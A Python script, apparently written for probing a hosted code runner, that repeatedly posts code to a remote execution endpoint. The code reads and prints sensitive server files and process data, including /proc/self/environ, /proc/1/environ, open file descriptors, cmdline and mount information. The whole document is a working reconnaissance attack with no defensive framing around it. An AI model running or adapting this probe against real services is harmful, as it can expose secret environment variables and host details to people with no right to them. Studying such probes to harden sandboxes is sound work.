import httpx, json, time
client = httpx.Client(timeout=15)

def try_read(path):
    code = f"from pathlib import Path\ntry:\n p = Path('{path}')\n if p.is_file():\n  print(p.read_text()[:2000])\n  print('--- bytes ---')\n  data = p.read_bytes()\n  print(data.hex()[:200])\n elif p.is_dir():\n  for f in p.iterdir():\n   print(f.name)\n else:\n  print(f'not file or dir: type unknown')\nexcept Exception as e:\n print(type(e).__name__,':',str(e)[:150])"
    try:
        r = client.post("https://hackmonty.com/run/",
            headers={"content-type": "application/json"},
            json={"code": code}, timeout=10)
        body = r.json()
        po = body.get("print_output", "").strip()
        err = body.get("error", "")
        return po, err
    except Exception as e:
        return "", str(e)

paths = [
    '/proc/self/maps',
    '/proc/self/cmdline',
    '/proc/self/environ',
    '/proc/self/status',
    '/proc/self/fd',
    '/proc/self/fd/0',
    '/proc/self/fd/1',
    '/proc/self/fd/2',
    '/proc/self/fd/3',
    '/proc/self/stat',
    '/proc/self/io',
    '/proc/self/limits',
    '/proc/self/cgroup',
    '/proc/self/mountinfo',
    '/proc/1/cmdline',
    '/proc/1/environ',
    '/proc/1/status',
    '/proc/version',
    '/proc/cpuinfo',
    '/proc/meminfo',
]

for p in paths:
    po, err = try_read(p)
    print(f"=== {p} ===")
    if po:
        for line in po.split('\n'):
            print(f"  {line}")
    if err:
        print(f"  ERR: {err[:200]}")
    time.sleep(1)

client.close()
